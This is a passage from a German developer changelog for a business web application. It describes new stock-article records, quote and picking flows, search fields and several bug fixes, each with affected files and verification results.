- **Betroffene Dateien:** `frontend/src/components/shared/{usePrintFiles.js,PrintDataSelector.jsx}`, `frontend/src/components/purchase/inquiry/PurchaseInquiryEmailModal.js`, `CLAUDE.md` (§5.9).
- **Verifikation:** Gegen die echte Funktion geprüft — bei S1, bei einem zweiten Postfach von S1, bei S2 und bei einer freien Adresse sind jeweils alle 3 Dateien sichtbar; vorausgewählt sind eigene + nicht zugeordnete (bei freier Adresse alle). Zwei Postfächer desselben Lieferanten verhalten sich identisch. `npx craco build` „Compiled successfully", Undef-Check 0 Fehler.

### Suchfeld für die Lieferantenauswahl im Versand-Dialog – 2026-08-15
- **Anlass:** Das Dropdown listet je Lieferant alle Postfächer; mit wachsendem Lieferantenstamm wird die Liste unhandlich.
- **Umsetzung:** `Input` mit clientseitiger Filterung über dem nativen `<select>` — dasselbe Muster wie in StockTab, Packliste und Musterlager. Bewusst **keine** Combobox: `ui/command.jsx` (cmdk) liegt zwar als ungenutztes shadcn-Boilerplate im Projekt, wäre aber das erste Vorkommen und ein neues Bedienparadigma an einer Stelle.
- **Suchfelder:** Lieferantenname, E-Mail-Adresse und Postfach-Bezeichnung. Trifft der **Name**, bleiben alle Postfächer des Lieferanten stehen — sonst müsste man erst den Namen und dann nochmal die Adresse suchen. Trifft nur eine Adresse oder Rolle, erscheint der Lieferant mit genau diesen Postfächern. Praktischer Nebeneffekt: „druck" sammelt die Druckdaten-Postfächer aller Lieferanten.
- **Trefferanzeige** („3 von 12 Lieferanten") erscheint nur bei aktiver Suche; Bezugsgröße sind die Lieferanten mit mindestens einer hinterlegten Adresse — die übrigen stehen ohnehin nie zur Wahl.
- **Betroffene Dateien:** `frontend/src/components/purchase/inquiry/PurchaseInquiryEmailModal.js`, `CLAUDE.md` (§5.9).
- **Verifikation:** Suchlogik gegen vier Lieferanten geprüft (Name-, Adress-, Rollentreffer, kein Treffer, Lieferant ohne Adresse taucht nie auf). `npx craco build` „Compiled successfully", Undef-Check 0 Fehler.
- **Nicht angefasst:** Die Kundenauswahl im Angebots-/AB-Modal und die Lieferantenauswahl im Bestell-Modal haben dasselbe Problem, waren aber nicht Teil der Anfrage.

### Suchfeld auch in Bestell- und Angebots-/AB-Versand – 2026-08-15
- **Anlass:** Dieselbe Enge wie beim Lieferanten-Dropdown der Einkaufsanfrage — das Bestell-Modal listet alle Lieferanten, das Angebots-/AB-Modal sogar den kompletten Kundenstamm.
- **Gemeinsame Komponente:** `shared/SearchField.jsx` (Eingabefeld + Trefferanzeige). Bewusst **ohne** Filterlogik: die Trefferregeln unterscheiden sich je Liste, ein generischer Matcher-Parameter hätte die Aufrufer nur umständlicher gemacht. Das EA-Modal wurde auf die Komponente umgestellt, seine Suchlogik blieb.
- **Suchfelder:** Bestellung → Lieferantenname + Adresse (`email_orders` vor `email_inquiries` vor `email`, ausgelagert nach `supplierEmail`). Angebot/AB → Firmierung bzw. Personenname, **Kundennummer** und Adresse; Kundennummer, weil im Alltag oft danach gegriffen wird.
- **Nebenaufräumung:** Der dreifach wiederholte Fallback für Kundenname und -adresse liegt jetzt je einmal als `customerName`/`customerEmail` im Modul statt inline in der Options-Schleife.
- **Reset beim Öffnen:** Das Angebots-/AB-Modal bleibt gemountet (`if (!show) return null` greift erst im Render), deshalb setzt `initEmailModal` die Suche zurück — sonst klebte die des letzten Aufrufs. Die beiden anderen Modals werden bedingt gerendert und starten ohnehin frisch.
- **Betroffene Dateien:** `frontend/src/components/shared/SearchField.jsx` (neu), `frontend/src/components/purchase/{inquiry/PurchaseInquiryEmailModal.js,purchase-order-detail/EmailModal.js}`, `frontend/src/components/sales/quote/EmailModal.js`, `CLAUDE.md` (§5.9).
- **Verifikation:** Beide Filter gegen Testdaten geprüft — Lieferant über Name und Adresse, Lieferant ohne Adresse taucht nie auf; Kunde über Firmierung, Kundennummer, Personenname und Adresse; kein Treffer ergibt 0. `npx craco build` „Compiled successfully", Undef-Check 0 Fehler.

### Lagerware: Stammsätze, Warnungen und Verkauf aus dem Lager – 2026-08-16
- **Anlass (aus der Praxis):** Lagerwaren sind Produkte, die dauerhaft vorgehalten, regelmäßig erneuert und oft direkt vom Lager zum Kunden geschickt werden. Drei Dinge fehlten dafür: feste (aber änderbare) Preise, Warnungen bei leerem/knappem Bestand und ein Weg, Lagerware im Angebot anzubieten.
- **Ausgangslage:** Der Lagerbestand-Tab war **rein abgeleitet** — er ist nichts anderes als die `packing_items` des Lager-Kunden, gruppiert nach Artikel+Variante (`logistics_service.get_internal_warehouse_stock`). Folgen: Eine aufgebrauchte Ware verschwand mitsamt Zeile (eine „leer"-Warnung war damit gar nicht möglich), es gab **nirgends** einen Preis im Lagerpfad, und Ware ließ sich nur über Wareneingang oder Restposten-Split einlagern.
- **Leitplanke:** Der neue Stammsatz führt **niemals eine Menge**. Der Bestand bleibt die `packing_items` — zwei Zahlen für dieselbe Frage waren hier schon einmal ein Fehler.

**Neu: `stock_articles` (Lagerartikel-Stammsatz)**
- `models/stock_article.py` — Schlüssel `(article_id, variant_id)`, dazu `price_per_1000` (VK-Festpreis), `purchase_price_per_1000` (EK, optional), `min_stock`, `supplier_id/_name` (für die Nachbestellung), `is_active`, `notes`. `normalize_variant_id` + `field_validator` machen aus `""` immer `None` — ein Unique-Index unterscheidet beides, der Bestands-Join und `perform_lager_pick` nicht.
- `routes/stock_articles.py` — `GET/POST/PUT/DELETE /stock-articles` und `POST /stock-articles/{id}/booking`. `POST` prüft Produkt und Variante gegen den Artikelstamm (404) und Dubletten (409); `initial_quantity` läuft über dieselbe Zugangsbuchung wie der Button. **`DELETE` entfernt nur den Stammsatz** — die Lagerpositionen bleiben stehen, sonst wäre es ein Warenverlust per Mausklick; die Ware fällt zurück auf `unmanaged`.
- `logistics_service.book_stock_in` — Zugang ohne Bestellung: neue Position beim Lager-Kunden (`offen`), Maße aus der Artikel-Variante, Audit-Zeile über das bestehende `append_warehouse_note`. Bewusst **ohne `purchase_order_id`** und immer eine **neue** Position: der Wareneingang erkennt über `purchase_order_id + position_number`, ob schon ein Item existiert — eine Handbuchung darf das nicht verfälschen (§5.5a).
- `scripts/migrate_stock_articles.py` (idempotent) legt den Partial-Unique-Index an und erzeugt aus vorhandenem Lagerbestand Stammsätze — **inaktiv und ohne Preis**, denn beides ist eine kaufmännische Entscheidung, die niemand raten darf.

**Bestand + Warnstufe zusammengeführt**
- `get_internal_warehouse_stock` ist **rein additiv** erweitert: jede Zeile trägt zusätzlich `stock_article` und `stock_level`, `totals` bekommt `kritisch` und `lagerartikel`. Die bestehenden Schlüssel (`items`, `planned`, `totals`, Statusnamen) blieben unangetastet — daran hängen StockTab, Dashboard-Kachel und drei Testsuiten.
- Lagerwaren **ohne** Bestand werden als eigene Zeilen mit Mengen 0 angehängt. Der frühere `if not rows: return`-Ausstieg musste dafür weg, sonst wären sie bei komplett leerem Lager verschwunden — genau im wichtigsten Fall.
- `logistics_service.stock_level(available_qty, master)` ist die einzige Stelle der Einstufung: `unmanaged` (kein **oder inaktiver** Stammsatz) · `empty` · `low` (unter `min_stock`) · `ok`.
  - **Bezugsgröße ist `offen`, nicht die Summe über `STOCK_STATUSES`.** Nur diese Menge kann `perform_lager_pick` entnehmen; über die Gesamtsumme zu warnen käme zu spät — der Bestand sähe voll aus, während nichts mehr lieferbar ist.
  - **Inaktiv ⇒ `unmanaged`** (beim Testen aufgefallen): sonst hätte jeder von der Migration angelegte Satz sofort „leer" gemeldet, obwohl er bewusst nicht geführt wird.
- Dashboard: `critical_stock_articles` in `DashboardStats`, Kachel „Lagerware kritisch" (rot bei > 0) mit Deep-Link `/logistik?tab=lagerbestand&critical=1`. `routes/dashboard.py` ruft dafür `get_internal_warehouse_stock` auf statt eine zweite Zählregel zu erfinden. `LogistikPage` wertet `?tab=` jetzt als Startwert aus (vorher fest `packliste`).

**Lagerbestand-Tab (`logistics/StockTab.js` 604 Z. → Shell)**
- Neuer Unterordner `logistics/stock/`: `useStockData.js` (Laden + alle Mutationen), `StockGroupDetails.jsx`, `PlannedDetails.jsx`, `StockArticleModal.jsx`, `StockBookingModal.jsx`, `stockFormat.jsx` (Raster, Formatierer, `StockLevelBadge`, `SortHeader`). `LagerPickModal`/`StockCorrectModal` unverändert, alle bestehenden `data-testid` übernommen.
- Neue Spalte **Festpreis**, Warn-Badges an der Zeile, Filter „nur kritische", Button „Lagerware hinzufügen" und je Zeile Zugang buchen · Angebot erstellen · Nachbestellen · bearbeiten/entfernen. **Achtung `GRID_COLS`:** die geplanten Zeilen mussten die neue Spalte als Platzhalter mitrendern, sonst bricht dort allein die Ausrichtung.

**Angebot (§5.1b)**
- `QuoteItem` + `SalesQuoteItemCreate`: `is_stock_item`, `stock_article_id` (dazu `picked_quantity`, `stock_picks` für die Auslagerung). `is_stock_item` ist **`Optional[bool]`** und wird in `build_quote_item` explizit über `bool(...)` gesetzt — über `_QUOTE_ITEM_COPIED_FIELDS` hätte `src.get()` bei jedem normalen Angebot `None` geliefert und die Vorabvalidierung `SalesQuote(**quote)` wäre mit 422 gescheitert. Also bei *jedem* Angebot.
- `build_quote_item` leert `variants` für Lagerware (sonst brächte die Basis-Varianten-Spiegelung Lieferant und EK zurück), `_auto_link_articles` überspringt sie (sonst entstünde bei jedem Angebot eine Geistervariante — die Position trägt nicht die volle Spezifikation, der Fingerprint träfe nie).
- `convert-to-purchase-order` trennt Lagerware **vor** der Lieferanten-Gruppierung heraus; sonst landete sie in `_no_supplier` und erzeugte eine Bestellung ohne Empfänger. Reines Lagerware-Angebot → 400 mit Klartext, **Status bleibt `approved`** (`ordered` behauptete eine Bestellung). Gemischt → Bestellung nur aus den Produktionspositionen, `skipped_stock_items` in der Antwort. Bei Angeboten ohne Lagerware fehlt das Feld, damit sich die Antwortform für bestehende Aufrufer nicht ändert.
- Formular: `StockArticlePicker.jsx` (Auswahl mit freiem Bestand und Festpreis), `useQuoteForm.applyStockArticle` belegt Spezifikation aus der Variante und Preise aus dem Stammsatz. Der 600-ms-Varianten-Regenerierungs-Effekt **überspringt** `is_stock_item` und `variantSigRef` wird vorbelegt — ohne beides hätte eine zweite Staffelmenge eine Variantentabelle gebaut und das VK-Feld mit dem Festpreis verdrängt (dieselbe Falle wie beim Duplizieren). Menge kommt weiter aus `staffed_prices[0]` (`positionQuantity`). Übersteigt sie den freien Bestand: **gelbe Warnung, keine Blockade**.
- Deep-Link `/sales/quotes?stock_article=<id>` neben `?duplicate=` — beide legen erst beim Speichern einen Beleg an, ein Abbruch hinterlässt keine Lücke im Nummernkreis.

**Auslagern statt bestellen (Auftragsbestätigung)**
- `GET /order-confirmations/{id}/stock-items` (Vorschau mit offener Menge und freiem Bestand aus `get_free_stock_quantities` — derselben Quelle, aus der der Pick nimmt) und `POST /order-confirmations/{id}/pick-stock`. Ausgelöst per Button auf der AB, **nicht** automatisch bei ihrer Erstellung: der Bestand soll nicht unbemerkt sinken.
- Je Position ein Aufruf des bestehenden `perform_lager_pick` ohne Termin → Position landet sofort beim Kunden (`in_verpackung`) und damit in der Pickliste; der Endpunkt trägt `order_confirmation_id`, `confirmation_number` und `quote_id` nach (`ALWAYS_INHERITED` kennt nur Kunde und Artikel).
- **Keine Mongo-Transaktion**, deshalb: Teilerfolge sind erlaubt, fortgeschrieben wird nur die tatsächlich entnommene `consumed_qty`, und `picked_quantity` wächst kumulativ — ein zweiter Aufruf zieht nur den Rest. Unterdeckung entnimmt anteilig und meldet den Rest, statt abzubrechen. Eine AB auf den Lager-Kunden wird vorher mit verständlicher Meldung abgefangen (`perform_lager_pick` würde generisch 400 werfen).
- Frontend: `sales/confirmation/StockPickModal.jsx`, Button nur wenn die AB Lagerware enthält.

**Nachbestellen:** `/purchase/inquiries?stock_article=<id>` befüllt die Einkaufsanfrage mit dem Lager-Kunden als Empfänger und der Ware aus dem Stammsatz. Legt bewusst **keinen** Beleg an; dass eine Bestellung auf den Lager-Kunden nach dem Wareneingang im Lagerbestand landet, funktionierte schon (§5.5a).

**Nachtrag 2026-08-17 (aus der Benutzung gemeldet):**
- **Der Empfänger ist bei einer Nachbestellung nicht wählbar.** Nur wenn die
  Ware auf den Lager-Kunden läuft, landet sie nach dem Wareneingang wieder im
  Lagerbestand — eine Auswahl anzubieten hieße, einen falschen Weg zu erlauben.
  Der Hook führt dafür `reorderStockArticle`; das Formular zeigt statt des
  Dropdowns ein gesperrtes Feld („ENOL Lager (Eigenes Lager)") mit Hinweis und
  trägt den Titel „Lagerware nachbestellen".
- **Die Filterleiste gehört zur Liste, nicht zum Formular.** `InquiryFilterBar`
  (Suche, Ordner, Status, Ersteller) wurde **immer** gerendert, auch bei offenem
  Formular — dort filterte sie eine Tabelle, die gar nicht sichtbar ist. Jetzt
  nur noch bei `!showForm`. Das betraf alle drei Wege ins Formular (neu,
  bearbeiten, nachbestellen), nicht nur die Nachbestellung.
- **„Lagerware auslagern" endete in einer Fehlermeldung, obwohl der Bestand
  sank** (gemeldet 2026-08-17). Der Mechanismus war **in Ordnung** — nachgestellt
  mit Lager 3.000 / AB 5.000: es werden 3.000 entnommen, `success: true`, Rest
  2.000 bleibt offen. Beim **zweiten** Aufruf ist das Lager leer, und der
  Dialog liess sich trotzdem bestaetigen: `perform_lager_pick` meldet dann
  „Kein verfügbarer Lagerbestand", der Endpunkt gibt `success: false` zurück und
  das UI zeigte einen roten Fehler. Aus Nutzersicht: „Zahl wird verringert, und
  trotzdem kommt ein Fehler."
  - **Ursache war die Vorbelegung:** Der Dialog schlug immer die **volle offene
    Menge** vor. Bei knappem Lager führte Bestätigen damit zwangsläufig in eine
    Fehlermeldung, obwohl eine Teilentnahme möglich gewesen wäre.
  - **Fix:** Vorbelegung ist jetzt `min(offene Menge, freier Bestand)` — der
    Vorschlag ist immer ausführbar. Ist gar nichts verfügbar, bleibt das Feld
    leer, der Bestätigen-Button ist **gesperrt**, und statt eines Fehlers nach
    dem Klick steht ein Hinweis im Dialog: erst Zugang buchen oder nachbestellen.
    Je Position zeigt eine rote Zeile „nichts im Lager"; die gelbe
    Überdeckungs-Warnung erscheint nur noch, wenn überhaupt etwas da ist.
  - **Toast:** Ein Teilerfolg heißt jetzt „Teilweise ausgelagert" statt
    „Ausgelagert" — vorher klang eine Entnahme mit offenem Rest wie ein voller
    Erfolg.
  - **Verifikation:** Drei Zustände durchgespielt — Lager 3.000/AB 5.000
    (Vorbelegung 3.000, Entnahme ohne Shortfall), Lager leer mit 2.000 offen
    (Vorbelegung leer, Button gesperrt, kein Aufruf), nach einer Zugangsbuchung
    von 2.000 wieder bedienbar und die AB vollständig ausgelagert. Testdaten
    entfernt.
- **Lieferantenauswahl blieb im Dropdown nicht stehen** (gemeldet über die
  Nachbestellung, betraf aber jede Einkaufsanfrage). Der `onChange` rief
  `updatePosition` **zweimal** hintereinander (`supplier_id`, dann
  `supplier_name`), und die Funktion arbeitete auf der Kopie aus dem Render
  (`const updated = [...positions]`). Beide Aufrufe gingen damit vom selben
  alten Stand aus, der zweite überschrieb den ersten — die `supplier_id` ging
  verloren, nur der Name blieb. Das `<select>` band auf `supplier_id` und sprang
  deshalb auf „Lieferant wählen…" zurück.
  - **Fix an beiden Enden:** Der Aufrufer schickt ID und Name als **einen**
    Patch über `updatePositionFields` (dafür wurde die Funktion angelegt), und
    `updatePosition` aktualisiert jetzt funktional (`setPositions(prev => …)`) —
    damit komponieren auch zwei Einzelaufrufe, statt sich zu überschreiben.
  - **Verifikation:** Alten und neuen Ablauf nachgebildet — alt endet mit
    `supplier_id: ""` bei gesetztem Namen (genau das gemeldete Verhalten), neu
    mit beidem; auch zwei Einzelaufrufe kommen jetzt richtig an. Dazu
    end-to-end: Anfrage mit Lieferant gespeichert und wieder gelesen
    (`EuroPack Solutions` samt ID im Beleg), Testanfrage entfernt.
- **„Neue Anfrage" ist bei offenem Formular ausgeblendet.** Der Button
  navigiert auf `/sales/inquiries?createForPurchase=true` und verwarf damit eine
  halb ausgefüllte Anfrage kommentarlos. **„Neuer Ordner" bleibt** stehen: der
  Dialog legt sich nur darüber, das Formular hat ein Ordner-Feld, und
  `createFolder` lädt die Liste neu — einen Ordner mittendrin anzulegen ist ein
  sinnvoller Griff, kein Datenverlust.

- **Betroffene Dateien:** neu `backend/models/stock_article.py`, `backend/routes/stock_articles.py`, `backend/scripts/migrate_stock_articles.py`, `backend/tests/{test_stock_articles.py,test_stock_quote_flow.py}`, `frontend/src/components/logistics/stock/*`, `frontend/src/components/sales/confirmation/StockPickModal.jsx`, `frontend/src/components/sales/quote/form/StockArticlePicker.jsx`; geändert `backend/{server.py,models/__init__.py,models/sales.py,models/settings.py,routes/dashboard.py,routes/main_router.py,routes/sales.py,services/logistics_service.py}`, `frontend/src/components/{Dashboard.js,LogistikPage.js,logistics/StockTab.js}`, `frontend/src/components/sales/{OrderConfirmationDetailPage.js,SalesQuoteDetailPage.js,SalesQuotesPage.js,quote/form/*}`, `frontend/src/components/purchase/purchase-inquiries/usePurchaseInquiries.js`, `CLAUDE.md` (§5.5c, §5.1b).
- **Verifikation:** `test_stock_articles.py` **18 passed**, `test_stock_quote_flow.py` **12 passed**; zusammen mit der Regression (`test_internal_warehouse.py`, `test_lager_pick.py`, `test_split_off.py`, `test_sales_quote_direct_create.py`, `test_samples.py`) **110 passed**. Migration zweimal gelaufen → idempotent; Seed-Pfad separat geprüft (ungepflegter Bestand → genau ein inaktiver Stammsatz ohne Preis, zweiter Lauf legt nichts nach). `npx craco build` „Compiled successfully", Undef-Check 0 Fehler. **Nicht** aufgerufen: `send-email` (Resend verschickt mit gültigem Key echt).
- **Testhygiene:** Beide neuen Suiten räumen über `request.addfinalizer` statt nach einem `yield` auf — ein Fehler im Fixture-**Setup** erreicht das `yield` nie und hinterließe sonst Leichen in der Datenbank (genau das ist beim ersten Lauf passiert und wurde gezielt nach Namenspräfix wieder aufgeräumt). Gelöscht werden nur Positionen der eigenen Testartikel, nie „alle Positionen des Lagers".
- **Vorbestehend rot:** `test_quote_variants.py` + `test_quote_variant_totals.py` (11×) hängen an fest verdrahteten IDs und Beträgen aus einem anderen Seed — mit `git stash` gegengeprüft, sie scheitern ohne diese Änderung identisch.
- **Nachtrag zum Bearbeiten-Dialog:** `PUT /stock-articles/{id}` wertet
  `exclude_unset` aus statt alle `None` zu verwerfen. Ein mitgeschicktes `null`
  ist eine Aussage („Festpreis wieder leeren", „Lieferant entfernen") — mit dem
  ursprünglichen `is not None`-Filter ließ sich ein einmal gesetzter Preis nie
  mehr entfernen. Abgesichert durch `test_festpreis_laesst_sich_wieder_leeren`.
- **Produktsuche im Lagerware-Modal (Nachtrag 2026-08-16):** Das separate
  Suchfeld über dem Produkt-Dropdown ist weg; gesucht wird jetzt **im
  Produktfeld selbst** (Combobox mit Vorschlagsliste, Muster wie
  `InquiryPositionForm`). Gefunden wird über den Produktnamen **und** über die
  `article_number_7` der Varianten. Ein Treffer über die Artikelnummer erscheint
  als eigene, eingerückte Zeile unter dem Produkt und setzt beim Klick Produkt
  **und** Variante — wer eine Nummer eintippt, meint genau diesen Artikel und
  soll sie nicht im zweiten Feld noch einmal suchen müssen. Logik als reine
  Funktion `matchArticles(articles, term)` exportiert.
  - **Gleiches Verhalten in der Anfrage (auf Wunsch nachgezogen):**
    `InquiryPositionForm` versprach im Platzhalter „Produkt suchen (Name,
    Nummer)…", filterte in `getFilteredArticles` aber ausschließlich über
    `article.name` — die Artikelnummer fand dort nichts. Die Suche läuft jetzt
    ebenfalls über `matchArticles`, samt anwählbarer Varianten-Zeilen. Das
    betrifft **Verkaufsanfrage und Angebotsformular zugleich**, weil beide
    dieselbe Komponente nutzen.
  - **Geteiltes Modul:** `matchArticles` liegt in
    `frontend/src/components/shared/articleSearch.js` (§5.1a) — zwei Kopien
    derselben Suchregel wären genau die Spiegelung, die dieses Repo an anderer
    Stelle schon teuer bezahlt hat.
  - **Ein Patch statt zwei:** Beim Treffer über die Artikelnummer werden
    Produkt- und Varianten-Patch zusammengeführt (`handleSelectArticleVariant`).
    Der Produkt-Patch setzt `template_values` zurück; in einem gemeinsamen Patch
    legt die Variante ihre Werte darüber, ohne von der Reihenfolge zweier
    `setState`-Aufrufe abzuhängen.
- **FIX „Bitte ein Produkt auswählen" beim Bearbeiten (2026-08-17, gemeldet):**
  „Lagerware bearbeiten" → VK ändern → Speichern schlug mit dieser Meldung fehl,
  obwohl das Produkt dort gar nicht bedienbar ist.
  - **Ursache:** `StockTab.openEditArticle` baute das `existing`-Objekt allein
    aus `group.stock_article`. Das ist `_stock_master_info(...)` und enthält
    bewusst **nur** die Stammsatz-Felder (Preise, Mindestbestand, Lieferant) —
    `article_id` steht an der Bestandszeile selbst. Im Dialog blieb `articleId`
    damit leer, und die Pflichtprüfung aus der **Neuanlage** schlug zu.
  - **Fix zweifach:** `openEditArticle` reicht `article_id`/`variant_id` von der
    Zeile mit; und die Produktprüfung greift nur noch bei `!isEdit` — beim
    Bearbeiten liegt das Produkt fest und wandert nicht einmal in die Payload,
    eine Pflichtprüfung darauf könnte dort nur falsch anschlagen.
  - **Nicht** geändert: `_stock_master_info` bleibt schlank. Produkt und Artikel
    stehen bereits an der Zeile; sie zusätzlich in den Stammsatz-Block zu legen
    hieße, dieselbe Identität an zwei Stellen zu führen.
  - **Verifikation:** Neuer Test `test_bestandszeile_traegt_produkt_und_artikel`
    (Zeile trägt `article_id`/`variant_id`, `stock_article` bewusst nicht).
    Dazu die Modal-Payload direkt gegen `PUT /stock-articles/{id}` gefahren:
    VK 10,00 → 12,50, im Tab sichtbar. `test_stock_articles.py` **19 passed**.
- **FIX leeres Kunden-Dropdown in der Einkaufsanfrage (2026-08-17, gemeldet):**
  Nach „Nachbestellen" war im Formular kein Kunde lesbar.
  - **Ursache, älter als dieses Feature:** `InquiryForm.js` rendert
    `{c.name}` — ein Kunde hat aber **kein** Feld `name`, sondern `company` bzw.
    Vor-/Nachname (`models/customer.py`). Es waren also **alle sechs** Kunden
    leer, nicht nur das Lager; über den Nachbestell-Weg fiel es nur endlich auf.
  - **Keine Datenschäden:** `POST /purchase-inquiries` leitet `customer_name`
    serverseitig aus dem Kundenstamm ab (`routes/purchase.py:316`) — die
    bestehenden Anfragen tragen korrekte Namen (EA-2026-00011 „ENOL Lager").
    Der Frontend-Payload schickte trotzdem `''`; jetzt schickt er das Label.
  - **Fix:** `customerLabel(c)` in `usePurchaseInquiries.js` (exportiert, damit
    Dropdown und Speichern nicht auseinanderlaufen): `company` → „Vorname
    Nachname" → Kundennummer → „Unbenannter Kunde". Der Lager-Kunde trägt im
    Dropdown zusätzlich „(Eigenes Lager)", damit bei einer Nachbestellung klar
    ist, wohin die Ware läuft.
  - **Verifikation:** Funktion aus der echten Datei gegen alle 6 Kunden der
    laufenden API — vorher 6 leere Einträge, jetzt 0; dazu 6 Randfälle
    (`null`, leeres Objekt, nur Kundennummer, nur Person, Firma schlägt Person,
    alles leer). Build grün, Undef-Check 0 Fehler, 93 Backend-Tests grün.
  - **Gleiche Fehlerklasse, auf Wunsch mitbehoben:**
    `purchase/purchase-order-detail/SupplierInfoCard.js` zeigte Ansprechpartner
    als `c.name` / `c.role`; `ContactPerson` hat aber `first_name`,
    `last_name`, `function` — sichtbar war nur die Telefonnummer, bei Kontakten
    ohne Telefon gar nichts.

### Einkaufsanfrage ließ sich nie speichern (color_count als Zahl) – FIX 2026-08-17
- **Gemeldet über den Nachbestell-Weg:** Formular öffnet sich, Absenden meldet
  „Anfrage konnte nicht gespeichert werden".
- **Ursache, weit älter als das Lagerware-Feature:**
  `usePurchaseInquiries.saveInquiry` mappte `color_count: parseInt(p.color_count) || 0`.
  `PurchaseInquiryItem.color_count` ist aber `Optional[str]` — wie in
  Verkaufsanfrage (`InquiryItem`) und Angebot (`QuoteItem`), die beide korrekt
  `pos.color_count || null` schicken. Der Server antwortete mit **422**
  („Input should be a valid string"). Das betraf **jede** Anfrage aus diesem
  Formular, nicht nur die Nachbestellung — gegengeprüft mit einer von Hand
  gefüllten Position (`color_count` 0 und 4 → beide 422, `'4'` und `null` → 200).
- **Warum String:** Die Farbanzahl ist keine Zahl. Die Variante der echten
  Lagerware trägt `'fz'` (Vollton/Sonderfarbe) — `parseInt('fz')` ergibt `NaN`,
  daraus wurde `0`. Der Wert war also nicht nur formal falsch, er ging auch
  inhaltlich verloren.
- **Warum es so lange unentdeckt blieb:** `catch { toast('Anfrage konnte nicht
  gespeichert werden') }` verschluckte die Server-Meldung vollständig. Der
  `catch` reicht jetzt `detail` durch (Feldname + Meldung bei
  Pydantic-Fehlerlisten), damit der nächste Validierungsfehler sofort lesbar ist.
- **Betroffene Dateien:**
  `frontend/src/components/purchase/purchase-inquiries/usePurchaseInquiries.js`.
- **Verifikation:** Payload des Nachbestell-Wegs gegen `POST /purchase-inquiries`
  → 200, gespeichert mit Kunde „ENOL Lager", Position „Headerbeutel / 9748627",
  Material `hdpe`, Farben `'fz'`, EK 10,00. Alle Testanfragen wieder gelöscht
  (Bestand vorher wie nachher 11). Build grün, Undef-Check 0 Fehler.
- **Geprüft und widerlegt:** Der Verdacht, `POST /purchase-inquiries` vergebe
  **doppelte** Nummern, hat sich **nicht** bestätigt — drei aufeinanderfolgende
  Anlagen ergaben `EINK-26081701/02/03`, also eindeutig.

### Einkaufsanfrage-Nummern: `EINK-…` an `numbering.py` vorbei – FIX 2026-08-17
- **Problem:** `POST /purchase-inquiries` vergab als **einziger** Endpunkt eine
  eigene Nummer (`EINK-000001`, bei nicht-numerischem Vorgänger als Fallback
  `EINK-<JJMMTT>01`) und ging damit am Nummernkreis vorbei. Der
  Konvertierungsweg `sales.py::convert_inquiry_to_purchase` nutzt seit jeher
  `generate_purchase_inquiry_number()` und schreibt `EA-JJJJ-NNNNN` (§5.3).
  Dieselbe Belegart trug damit zwei Nummernformate — sichtbar, sobald man eine
  Anfrage von Hand statt über die Konvertierung anlegte (etwa beim
  Nachbestellen von Lagerware).
- **Fix:** Der Endpunkt ruft jetzt `generate_purchase_inquiry_number()`. Damit
  gilt auch hier das konfigurierte Präfix aus Einstellungen → Geschäftsregeln →
  Nummernkreise (`_get_number_config` liest `business_rules.number_sequences`);
  vorher war `EINK-` hartkodiert und ignorierte die Einstellung.
- **Gefahrlos umstellbar, weil:** `EINK-` kam im ganzen Code nur an diesen vier
  Zeilen vor und **kein einziges Dokument** in der Datenbank trug eine solche
  Nummer — die 11 vorhandenen Anfragen sind alle `EA-2026-000xx`.
- **Betroffene Dateien:** `backend/routes/purchase.py`.
- **Verifikation:** Drei Anlagen über den manuellen Endpunkt ergaben
  `EA-2026-00012/13/14` — Präfix korrekt, eindeutig, lückenlos an
  `EA-2026-00011` anschließend; Testanfragen danach entfernt (Bestand wieder
  11). Backend lädt sauber (311 Routen), 93 Tests grün.
- **Bekannte Eigenschaft, unverändert:** `_next_count_by_regex` zählt
  vorhandene Dokumente und gibt `count + 1` zurück. Wird eine Anfrage
  **gelöscht**, kann die nächste Nummer eine bereits vergebene wiederholen —
  das gilt repo-weit für alle Belegarten (siehe Nummernkreis-Falle) und wurde
  hier bewusst nicht angefasst.

### Ansprechpartner: Name und Funktion waren unsichtbar – FIX 2026-08-17
- **Problem:** `SupplierInfoCard` (Bestell-Detailseite) las `c.name`/`c.role`.
  Beides gibt es an `ContactPerson` nicht — die Zeile blieb leer bzw. zeigte
  allein die Telefonnummer.
- **Zweiter Befund:** Die deutschen Funktionsbezeichnungen lagen **dreifach**
  im Projekt — als Konstante in `CustomerContactsSection`, hartcodiert als
  `<option>`-Liste in `SupplierDetailPage`, und in der **Anzeige** beider
  Seiten gar nicht: dort stand `contact.function?.replace('_', ' ')`, also der
  rohe englische Enum-Wert („managing director" statt „Geschäftsführer") — in
  einer durchgängig deutschen Oberfläche.
- **Fix:** Neues `frontend/src/components/shared/contactLabels.js` mit
  `CONTACT_FUNCTIONS` (die eine Liste), `contactName(c)` und
  `contactFunctionLabel(value)`. Alle drei Stellen nutzen es jetzt; die beiden
  Duplikate der Liste sind weg.
  - `contactFunctionLabel` **verschluckt unbekannte Werte nicht**, sondern macht
    sie lesbar (`neuer_wert` → „neuer wert"): ein neu hinzugefügter Enum-Wert
    soll auffallen, nicht unsichtbar werden.
  - Kontakte ohne Namen fallen in der Bestellansicht auf „—" zurück, damit die
    Zeile nicht leer wirkt.
- **Betroffene Dateien:** `frontend/src/components/shared/contactLabels.js`
  (neu), `frontend/src/components/purchase/purchase-order-detail/SupplierInfoCard.js`,
  `frontend/src/components/SupplierDetailPage.js`,
  `frontend/src/components/customer-detail/CustomerContactsSection.js`,
  `CLAUDE.md` (§5.1a).
- **Verifikation:** Gegen einen eigens angelegten Testlieferanten mit drei
  Kontakten geprüft — „Anna Meier (Geschäftsführer) · 0221 12345" statt vorher
  „ · 0221 12345", „Bernd Schulz (Einkäufer)" statt einer leeren Zeile,
  namenloser Kontakt als „— (Sonstiges)"; Testlieferant danach entfernt.
  Alle 8 `ContactFunction`-Werte haben ein deutsches Label. Build grün,
  Undef-Check 0 Fehler.
- **Erste Nutzung im Browser (2026-08-16):** Lagerware „Headerbeutel" (VK 10,00 /
  EK 6,00 je 1.000, Mindestbestand 10.000) angelegt und 22.222 Stk. per Zugang
  gebucht — Bestand, Stammsatz und Audit-Zeile stehen korrekt im Tab.
- **Offen:** Angebot aus Lagerware, AB-Auslagerung und Nachbestellen sind im
  Browser noch nicht durchgeklickt (nur automatisiert geprüft).

### Belegnummern: keine Wiederverwendung nach dem Löschen – 2026-08-17
- **Anlass (gemeldet):** Nach dem Löschen eines Belegs vergab das System die
  bereits verwendete Nummer erneut.
- **Ursache, repo-weit:** Alle Generatoren in `routes/helpers/numbering.py`
  leiteten die Nummer aus dem **Bestand** ab — `_next_count_by_regex` als
